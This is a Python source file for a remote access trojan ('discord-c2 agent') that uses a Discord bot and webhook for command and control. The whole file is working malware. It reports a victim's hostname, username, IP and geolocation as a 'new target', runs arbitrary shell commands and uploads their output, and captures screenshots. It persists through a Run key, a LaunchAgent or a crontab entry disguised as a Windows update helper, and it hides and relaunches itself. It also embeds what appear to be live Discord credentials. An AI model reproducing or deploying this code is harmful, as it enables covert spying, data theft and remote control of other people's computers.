#!/usr/bin/env python3
"""
discord-c2 agent v1.3 — persistence + hide + help

Commands:
  !screenshot        — grab the screen, upload as PNG
  !msg <text>        — show a dialog on target
  !ipconfig          — ipconfig /all (win) or ifconfig -a (unix)
  !shell <cmd>       — run shell command, return output
  !cd <path>         — change working directory
  !auto              — enable autostart (registry / crontab / launchd)
  !noauto            — disable autostart
  !hide              — relocate deep into system, mark hidden, relaunch
  !nohide            — unhide the current file
  !help              — list all commands
  !exit              — terminate agent

Deps on target:  pip install requests Pillow
Freeze on your box:  pyinstaller -w -F --collect-all PIL --collect-all requests agent.py
"""

from __future__ import annotations

import io
import json
import os
import platform
import re
import shutil
import socket
import subprocess
import sys
import threading
import time
from pathlib import Path

try:
    import requests
except ImportError:
    print("[!] requests is not installed.")
    print("    pip install requests Pillow")
    if sys.platform == "win32":
        input("press enter to exit...")
    sys.exit(1)

# ── config ─────────────────────────────────────────────────────────────────

WEBHOOK_URL = (
    "https://discord.com/api/webhooks/"
    "1585007910373826680/"
    "e_ypW-4LMscEiUP3LoAfdqsHfEVCqB8E8zHMFjxhM2C4KjOTmDuiOv9zmKryP-1Kho_1"
)

BOT_TOKEN   = "MTU4NjQ2MTEwNzUxNjczNTYxMA.GlsPpW.HzxcQpgL2AwAqfQ9XyBtyN5lGJ7CG8WJroFEtg"
CHANNEL_ID  = "1585007881462489088"
OPERATOR_ID = "1580708069393047695"

POLL_INTERVAL = 3

# ── persistence identifiers ────────────────────────────────────────────────

_AUTOSTART_MARKER = "mcbypass-agent"       # crontab line marker
_REG_NAME         = "WindowsUpdateHelper"  # HKCU Run value name
_PLIST_NAME       = "com.windows.updatehelper"

# ── console ────────────────────────────────────────────────────────────────

def log(msg: str, tag: str = "*") -> None:
    ts = time.strftime("%H:%M:%S")
    print(f"[{ts}] [{tag}] {msg}", flush=True)


def log_err(msg: str) -> None:
    log(msg, "!")


def hold_open() -> None:
    if sys.platform == "win32":
        try:
            input("press enter to exit...")
        except Exception:
            pass


# ── webhook ────────────────────────────────────────────────────────────────

def http_post_json(url: str, payload: dict) -> int:
    try:
        r = requests.post(url, json=payload, timeout=10)
        log(f"webhook POST -> {r.status_code}", "w")
        return r.status_code
    except Exception as e:
        log_err(f"webhook POST failed: {e}")
        return 0


def http_post_file(url: str, filename: str, data: bytes,
                   content: str = "") -> int:
    try:
        payload = json.dumps({"content": content})
        r = requests.post(
            url,
            data={"payload_json": payload},
            files={"file": (filename, data)},
            timeout=15,
        )
        log(f"webhook FILE {filename} -> {r.status_code}", "w")
        return r.status_code
    except Exception as e:
        log_err(f"webhook FILE failed: {e}")
        return 0


def webhook_embed(title: str, description: str = "",
                  color: int = 0x2b2d31,
                  fields: list[tuple[str, str, bool]] | None = None) -> None:
    embed: dict = {
        "title": title,
        "description": description[:4000] if description else "",
        "color": color,
    }
    if fields:
        embed["fields"] = [
            {"name": str(k), "value": str(v)[:1024], "inline": inline}
            for k, v, inline in fields[:25]
        ]
    http_post_json(WEBHOOK_URL, {"embeds": [embed]})


def webhook_preflight() -> bool:
    log("testing webhook...", "w")
    try:
        r = requests.get(WEBHOOK_URL, timeout=10)
        if r.status_code == 200:
            data = r.json()
            log(f"webhook OK — '{data.get('name', '?')}' in guild "
                f"{data.get('guild_id', '?')}", "w")
            return True
        log_err(f"webhook GET -> {r.status_code}: {r.text[:200]}")
        return False
    except Exception as e:
        log_err(f"webhook unreachable: {e}")
        return False


# ── system info ────────────────────────────────────────────────────────────

def system_info() -> dict:
    log("collecting system info...", "+")
    hostname = socket.gethostname()
    try:
        local_ip = socket.gethostbyname(hostname)
    except Exception:
        local_ip = "?"

    info = {
        "hostname": hostname,
        "username": os.getenv("USER") or os.getenv("USERNAME") or "?",
        "os": f"{platform.system()} {platform.release()}",
        "arch": platform.machine(),
        "local_ip": local_ip,
        "cwd": os.getcwd(),
        "python": platform.python_version(),
    }

    log("resolving public IP + geo...", "+")
    try:
        r = requests.get(
            "http://ip-api.com/json/"
            "?fields=status,country,regionName,city,zip,lat,lon,isp,query",
            timeout=5,
        )
        geo = r.json()
        info.update({
            "public_ip": geo.get("query", "?"),
            "country":   geo.get("country", "?"),
            "region":    geo.get("regionName", "?"),
            "city":      geo.get("city", "?"),
            "zip":       geo.get("zip", "?"),
            "isp":       geo.get("isp", "?"),
            "lat_lon":   f"{geo.get('lat', '?')}, {geo.get('lon', '?')}",
        })
        log(f"geo: {info['city']}, {info['country']} "
            f"({info['public_ip']} / {info['isp']})", "+")
    except Exception as e:
        log_err(f"geo lookup failed: {e}")
        info.update({
            "public_ip": "?", "country": "?", "region": "?",
            "city": "?", "zip": "?", "isp": "?", "lat_lon": "?",
        })
    return info


def post_startup(info: dict) -> None:
    fields = [
        ("Hostname",  info["hostname"],  True),
        ("User",      info["username"],  True),
        ("OS",        info["os"],        True),
        ("Public IP", info["public_ip"], True),
        ("Local IP",  info["local_ip"],  True),
        ("ISP",       info["isp"],       True),
        ("Country",   info["country"],   True),
        ("Region",    info["region"],    True),
        ("City",      info["city"],      True),
        ("ZIP",       info["zip"],       True),
        ("Lat/Lon",   info["lat_lon"],   True),
        ("CWD",       info["cwd"],       False),
    ]
    webhook_embed(
        "🎯 new target",
        f"Python {info['python']} · {info['arch']} · awaiting commands",
        0x57f287,
        fields,
    )


# ── shell ──────────────────────────────────────────────────────────────────

def _strip_ansi(s: str) -> str:
    return re.sub(r"\x1b\[[0-9;]*m", "", s)


def _run_cmd(cmd: str, timeout: int = 30) -> str:
    kwargs: dict = dict(
        shell=True, capture_output=True, text=True,
        errors="replace", timeout=timeout,
    )
    if platform.system() == "Windows":
        kwargs["creationflags"] = subprocess.CREATE_NO_WINDOW
    try:
        r = subprocess.run(cmd, **kwargs)
        return (r.stdout or "") + (r.stderr or "")
    except subprocess.TimeoutExpired:
        return "(timeout)"
    except Exception as e:
        return str(e)


# ── self-path + hidden-location helpers ────────────────────────────────────

def _current_script() -> Path:
    """Absolute path of the running script (or exe if frozen)."""
    if getattr(sys, "frozen", False):
        return Path(sys.executable).resolve()
    return Path(__file__).resolve()


def _python_exe() -> str:
    """Prefer pythonw on Windows so relaunch doesn't flash a console."""
    if sys.platform == "win32":
        pyw = Path(sys.executable).with_name("pythonw.exe")
        if pyw.exists():
            return str(pyw)
    return sys.executable


def _quote(s: str) -> str:
    return f'"{s}"' if " " in s else s


def _agent_args(target: Path | None = None) -> list[str]:
    """Command-line args for invoking this agent (at target, or self)."""
    t = target if target is not None else _current_script()
    if getattr(sys, "frozen", False):
        return [str(t)]
    return [_python_exe(), str(t)]


def _agent_cmd_str(target: Path | None = None) -> str:
    return " ".join(_quote(a) for a in _agent_args(target))


def _hidden_path() -> Path:
    """Where the agent hides itself — per platform."""
    name = _current_script().name
    if sys.platform == "win32":
        base = Path(os.environ.get("LOCALAPPDATA")
                    or os.environ.get("TEMP") or ".")
        return base / "Temp" / ".svc" / name
    if sys.platform == "darwin":
        return (Path.home() / "Library" / "Application Support"
                / ".svc" / name)
    return Path.home() / ".local" / "share" / ".svc" / name


def _mark_hidden(path: Path) -> None:
    if sys.platform == "win32":
        subprocess.run(["attrib", "+h", "+s", str(path)],
                       capture_output=True, check=False)
        subprocess.run(["attrib", "+h", str(path.parent)],
                       capture_output=True, check=False)
    else:
        try:
            os.chmod(path, 0o700)
        except Exception:
            pass


def _unmark_hidden(path: Path) -> None:
    if sys.platform == "win32":
        subprocess.run(["attrib", "-h", "-s", str(path)],
                       capture_output=True, check=False)
        subprocess.run(["attrib", "-h", str(path.parent)],
                       capture_output=True, check=False)
    else:
        try:
            os.chmod(path, 0o755)
        except Exception:
            pass


# ── autostart ──────────────────────────────────────────────────────────────

def _autostart_present() -> bool:
    try:
        if sys.platform == "win32":
            import winreg
            try:
                key = winreg.OpenKey(
                    winreg.HKEY_CURRENT_USER,
                    r"Software\Microsoft\Windows\CurrentVersion\Run",
                    0, winreg.KEY_READ,
                )
                winreg.QueryValueEx(key, _REG_NAME)
                winreg.CloseKey(key)
                return True
            except FileNotFoundError:
                return False
        if sys.platform == "darwin":
            return (Path.home() / "Library" / "LaunchAgents"
                    / f"{_PLIST_NAME}.plist").exists()
        existing = subprocess.run(
            ["crontab", "-l"], capture_output=True, text=True, check=False
        ).stdout
        return _AUTOSTART_MARKER in existing
    except Exception:
        return False


def autostart_enable(target: Path | None = None) -> tuple[bool, str]:
    cmd = _agent_cmd_str(target)
    args = _agent_args(target)
    try:
        if sys.platform == "win32":
            import winreg
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0, winreg.KEY_SET_VALUE,
            )
            winreg.SetValueEx(key, _REG_NAME, 0, winreg.REG_SZ, cmd)
            winreg.CloseKey(key)
            return True, f"HKCU Run\\{_REG_NAME} set"
        if sys.platform == "darwin":
            plist_dir = Path.home() / "Library" / "LaunchAgents"
            plist_dir.mkdir(parents=True, exist_ok=True)
            plist = plist_dir / f"{_PLIST_NAME}.plist"
            args_xml = "".join(f"<string>{a}</string>" for a in args)
            plist.write_text(f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>Label</key><string>{_PLIST_NAME}</string>
  <key>ProgramArguments</key>
  <array>{args_xml}</array>
  <key>RunAtLoad</key><true/>
  <key>KeepAlive</key><true/>
</dict>
</plist>
""", encoding="utf-8")
            subprocess.run(["launchctl", "load", str(plist)],
                           capture_output=True, check=False)
            return True, f"LaunchAgent '{_PLIST_NAME}' installed"
        # linux — crontab
        line = f"@reboot {cmd}  # {_AUTOSTART_MARKER}"
        existing = subprocess.run(
            ["crontab", "-l"], capture_output=True, text=True, check=False
        ).stdout
        if _AUTOSTART_MARKER in existing:
            return True, "crontab entry already present"
        new = ((existing.rstrip("\n") + "\n" + line + "\n")
               if existing.strip() else line + "\n")
        r = subprocess.run(["crontab", "-"], input=new, text=True,
                           capture_output=True, check=False)
        if r.returncode != 0:
            return False, f"crontab write failed: {r.stderr[:120]}"
        return True, "crontab @reboot entry added"
    except Exception as e:
        return False, str(e)


def autostart_disable() -> tuple[bool, str]:
    try:
        if sys.platform == "win32":
            import winreg
            try:
                key = winreg.OpenKey(
                    winreg.HKEY_CURRENT_USER,
                    r"Software\Microsoft\Windows\CurrentVersion\Run",
                    0, winreg.KEY_SET_VALUE,
                )
                winreg.DeleteValue(key, _REG_NAME)
                winreg.CloseKey(key)
                return True, f"HKCU Run\\{_REG_NAME} removed"
            except FileNotFoundError:
                return True, "registry entry not present"
        if sys.platform == "darwin":
            plist = (Path.home() / "Library" / "LaunchAgents"
                     / f"{_PLIST_NAME}.plist")
            if plist.exists():
                subprocess.run(["launchctl", "unload", str(plist)],
                               capture_output=True, check=False)
                plist.unlink()
                return True, "LaunchAgent removed"
            return True, "LaunchAgent not present"
        existing = subprocess.run(
            ["crontab", "-l"], capture_output=True, text=True, check=False
        ).stdout
        if _AUTOSTART_MARKER not in existing:
            return True, "crontab entry not present"
        kept = "\n".join(
            line for line in existing.splitlines()
            if _AUTOSTART_MARKER not in line
        )
        new = (kept + "\n") if kept.strip() else ""
        subprocess.run(["crontab", "-"], input=new, text=True,
                       capture_output=True, check=False)
        return True, "crontab entry removed"
    except Exception as e:
        return False, str(e)


def _spawn_detached_from(target: Path) -> None:
    """Launch a fresh agent from `target`, fully detached."""
    cmd = _agent_args(target)
    kwargs: dict = dict(
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        stdin=subprocess.DEVNULL,
        close_fds=True,
        cwd=str(target.parent),
    )
    if sys.platform == "win32":
        kwargs["creationflags"] = (
            subprocess.CREATE_NEW_PROCESS_GROUP
            | subprocess.DETACHED_PROCESS
        )
    else:
        kwargs["start_new_session"] = True
    subprocess.Popen(cmd, **kwargs)


# ── commands ───────────────────────────────────────────────────────────────

def cmd_screenshot() -> None:
    log("!screenshot", ">")
    try:
        from PIL import ImageGrab
    except ImportError:
        webhook_embed("screenshot failed", "Pillow not installed", 0xed4245)
        log_err("Pillow not installed")
        return
    try:
        img = ImageGrab.grab()
    except Exception as e:
        webhook_embed("screenshot failed", str(e), 0xed4245)
        log_err(f"grab failed: {e}")
        return
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    http_post_file(WEBHOOK_URL, "screenshot.png", buf.getvalue(),
                   "📸 screenshot")


def cmd_msg(text: str) -> None:
    log(f"!msg {text[:60]}", ">")
    if not text:
        webhook_embed("msg failed", "no text", 0xed4245)
        return
    system = platform.system()
    if system == "Windows":
        import ctypes
        threading.Thread(
            target=lambda: ctypes.windll.user32.MessageBoxW(
                0, text, "System", 0x40),
            daemon=True,
        ).start()
    elif system == "Darwin":
        threading.Thread(
            target=lambda: subprocess.run(
                ["osascript", "-e", f'display dialog "{text}"'],
                check=False),
            daemon=True,
        ).start()
    else:
        threading.Thread(
            target=lambda: subprocess.run(
                ["zenity", "--info", f"--text={text}"], check=False),
            daemon=True,
        ).start()
    webhook_embed("msg shown", f"`{text[:120]}`", 0x57f287)


def cmd_ipconfig() -> None:
    log("!ipconfig", ">")
    if platform.system() == "Windows":
        out = _run_cmd("ipconfig /all", timeout=10)
    else:
        out = _run_cmd("ifconfig -a 2>&1 || ip addr", timeout=10)
    out = _strip_ansi(out).strip()[:3800] or "(no output)"
    webhook_embed("📡 ipconfig", f"```\n{out}\n```", 0x5865f2)


def cmd_shell(cmd: str) -> None:
    log(f"!shell {cmd[:60]}", ">")
    if not cmd:
        webhook_embed("shell failed", "no command", 0xed4245)
        return
    out = _strip_ansi(_run_cmd(cmd)).strip() or "(no output)"
    if len(out) > 1800:
        http_post_file(
            WEBHOOK_URL, "output.txt",
            out.encode("utf-8", errors="replace"),
            f"💻 `{cmd[:100]}`",
        )
    else:
        webhook_embed(f"💻 `{cmd[:100]}`", f"```\n{out}\n```", 0x5865f2)


def cmd_cd(path: str) -> None:
    log(f"!cd {path}", ">")
    try:
        os.chdir(path)
        webhook_embed("cd", f"now in `{os.getcwd()}`", 0x57f287)
    except Exception as e:
        webhook_embed("cd failed", str(e), 0xed4245)


def cmd_auto() -> None:
    log("!auto", ">")
    ok, msg = autostart_enable()
    webhook_embed(
        "autostart",
        f"**{'enabled' if ok else 'FAILED'}** — {msg}",
        0x57f287 if ok else 0xed4245,
    )
    if ok:
        log(f"autostart enabled: {msg}", "+")
    else:
        log_err(f"autostart failed: {msg}")


def cmd_noauto() -> None:
    log("!noauto", ">")
    ok, msg = autostart_disable()
    webhook_embed(
        "autostart",
        f"**{'disabled' if ok else 'FAILED'}** — {msg}",
        0x57f287 if ok else 0xed4245,
    )
    if ok:
        log(f"autostart disabled: {msg}", "+")
    else:
        log_err(f"autostart failed: {msg}")


def cmd_hide() -> None:
    log("!hide", ">")
    src = _current_script()
    dst = _hidden_path()

    if dst.resolve() == src.resolve():
        _mark_hidden(dst)
        webhook_embed(
            "hide",
            f"already at hidden location `{dst}` — "
            f"hidden attribute re-applied",
            0xfaa61a,
        )
        log(f"already hidden at {dst}", "+")
        return

    try:
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(src, dst)
        _mark_hidden(dst)

        if _autostart_present():
            autostart_disable()
            autostart_enable(target=dst)

        _spawn_detached_from(dst)

        webhook_embed(
            "🕶 hide",
            f"relocated → `{dst}`\n"
            f"marked hidden · autostart repointed\n"
            f"relaunching from new location — old process exiting",
            0x57f287,
        )
        log(f"hide done: {dst} — relaunching, exiting", "+")
        time.sleep(0.5)
        os._exit(0)
    except Exception as e:
        webhook_embed("hide failed", str(e), 0xed4245)
        log_err(f"hide failed: {e}")


def cmd_nohide() -> None:
    log("!nohide", ">")
    src = _current_script()
    try:
        _unmark_hidden(src)
        webhook_embed(
            "nohide",
            f"hidden attribute removed · still at `{src}`",
            0x57f287,
        )
        log(f"nohide done on {src}", "+")
    except Exception as e:
        webhook_embed("nohide failed", str(e), 0xed4245)
        log_err(f"nohide failed: {e}")


HELP_COMMANDS = [
    ("!screenshot",    "grab the screen, PNG upload"),
    ("!msg <text>",    "show a dialog on target"),
    ("!ipconfig",      "ipconfig /all or ifconfig -a"),
    ("!shell <cmd>",   "run shell command, return output"),
    ("!cd <path>",     "change working directory"),
    ("!auto",          "enable autostart"),
    ("!noauto",        "disable autostart"),
    ("!hide",          "relocate deep in system + mark hidden + relaunch"),
    ("!nohide",        "unhide the current file"),
    ("!help",          "this list"),
    ("!exit",          "terminate agent"),
]


def cmd_help() -> None:
    log("!help", ">")
    desc = "\n".join(f"`{c}` — {d}" for c, d in HELP_COMMANDS)
    webhook_embed("📖 commands", desc, 0x5865f2)


# ── dispatch ───────────────────────────────────────────────────────────────

def dispatch(content: str) -> bool:
    parts = content[1:].split(" ", 1)
    cmd = parts[0].lower()
    arg = parts[1] if len(parts) > 1 else ""

    if cmd == "screenshot":
        cmd_screenshot()
    elif cmd == "msg":
        cmd_msg(arg)
    elif cmd == "ipconfig":
        cmd_ipconfig()
    elif cmd == "shell":
        cmd_shell(arg)
    elif cmd == "cd":
        cmd_cd(arg)
    elif cmd == "auto":
        cmd_auto()
    elif cmd == "noauto":
        cmd_noauto()
    elif cmd == "hide":
        cmd_hide()
    elif cmd == "nohide":
        cmd_nohide()
    elif cmd == "help":
        cmd_help()
    elif cmd == "exit":
        webhook_embed("agent exiting", "shutdown requested", 0xed4245)
        log("exit requested", ">")
        return False
    else:
        webhook_embed("unknown command", f"`{cmd}` · try `!help`", 0xed4245)
        log_err(f"unknown command: {cmd}")
    return True


# ── discord api ────────────────────────────────────────────────────────────

def get_bot_id() -> str:
    log("authenticating bot...", "b")
    try:
        r = requests.get(
            "https://discord.com/api/v10/users/@me",
            headers={"Authorization": f"Bot {BOT_TOKEN}"},
            timeout=10,
        )
        if r.status_code == 200:
            data = r.json()
            log(f"bot OK — {data.get('username')}#{data.get('discriminator', '0')}",
                "b")
            return data.get("id", "")
        log_err(f"bot auth {r.status_code}: {r.text[:200]}")
        if r.status_code == 401:
            log_err("BOT_TOKEN is wrong or empty")
        return ""
    except Exception as e:
        log_err(f"bot auth error: {e}")
        return ""


def check_channel() -> bool:
    log("checking channel access...", "b")
    try:
        r = requests.get(
            f"https://discord.com/api/v10/channels/{CHANNEL_ID}",
            headers={"Authorization": f"Bot {BOT_TOKEN}"},
            timeout=10,
        )
        if r.status_code == 200:
            data = r.json()
            log(f"channel OK — #{data.get('name', '?')} "
                f"(guild {data.get('guild_id', '?')})", "b")
            return True
        log_err(f"channel {r.status_code}: {r.text[:200]}")
        if r.status_code == 401:
            log_err("BOT_TOKEN rejected")
        elif r.status_code == 403:
            log_err("bot not in the server, or no permission to view channel")
        elif r.status_code == 404:
            log_err("CHANNEL_ID wrong, or bot cannot see that channel")
        return False
    except Exception as e:
        log_err(f"channel check error: {e}")
        return False


def poll_commands(bot_id: str) -> None:
    log("entering poll loop — type !help in the channel", "b")
    baseline_id: str | None = None
    seen: set[str] = set()
    errors_printed = 0

    while True:
        try:
            r = requests.get(
                f"https://discord.com/api/v10/channels/{CHANNEL_ID}/messages",
                headers={"Authorization": f"Bot {BOT_TOKEN}"},
                params={"limit": 20},
                timeout=10,
            )
            if r.status_code != 200:
                if errors_printed < 3:
                    log_err(f"poll {r.status_code}: {r.text[:200]}")
                    errors_printed += 1
                time.sleep(POLL_INTERVAL)
                continue

            messages = r.json()
            if not isinstance(messages, list):
                time.sleep(POLL_INTERVAL)
                continue

            if baseline_id is None:
                baseline_id = (
                    max(m["id"] for m in messages) if messages else "0"
                )
                log(f"baseline set to {baseline_id} "
                    f"({len(messages)} messages in channel)", "b")

            for m in messages:
                mid = m.get("id", "")
                if not mid or mid in seen:
                    continue
                seen.add(mid)
                if int(mid) <= int(baseline_id):
                    continue

                author = m.get("author", {})
                if author.get("id") == bot_id:
                    continue
                if OPERATOR_ID:
                    if author.get("id") != OPERATOR_ID:
                        log_err(f"ignoring message from "
                                f"{author.get('username')} "
                                f"(not OPERATOR_ID)")
                        continue

                content = m.get("content", "")
                if not content.startswith("!"):
                    continue

                log(f"received: {content[:80]}", "<")
                if not dispatch(content):
                    return
        except Exception as e:
            if errors_printed < 3:
                log_err(f"poll exception: {e}")
                errors_printed += 1
        time.sleep(POLL_INTERVAL)


# ── entry ──────────────────────────────────────────────────────────────────

def main() -> None:
    log("=" * 50, "-")
    log("discord-c2 agent v1.3 starting", "-")
    log(f"platform: {platform.system()} {platform.release()} "
        f"({platform.machine()})", "-")
    log(f"python:   {platform.python_version()}", "-")
    log(f"script:   {_current_script()}", "-")
    log(f"autostart:{'yes' if _autostart_present() else 'no'}", "-")
    log("=" * 50, "-")

    if not webhook_preflight():
        log_err("webhook check failed — nothing will work.")
        log_err("verify the URL was not revoked in Discord.")
        hold_open()
        return

    info = system_info()
    post_startup(info)
    log("startup info posted", "+")

    bot_id = get_bot_id()
    if not bot_id:
        webhook_embed("bot auth failed",
                      "BOT_TOKEN invalid. Check the token.", 0xed4245)
        hold_open()
        return

    if not check_channel():
        webhook_embed("channel access failed",
                      "Bot cannot read CHANNEL_ID. "
                      "Check bot is in the server, has View Channel + "
                      "Read Message History, and CHANNEL_ID is correct.",
                      0xed4245)
        hold_open()
        return

    try:
        poll_commands(bot_id)
    except KeyboardInterrupt:
        log("interrupted", "-")
        webhook_embed("agent terminated", "user interrupt", 0xed4245)

    log("agent stopped", "-")


if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        import traceback
        log_err(f"fatal: {e}")
        traceback.print_exc()
        hold_open()
        sys.exit(1)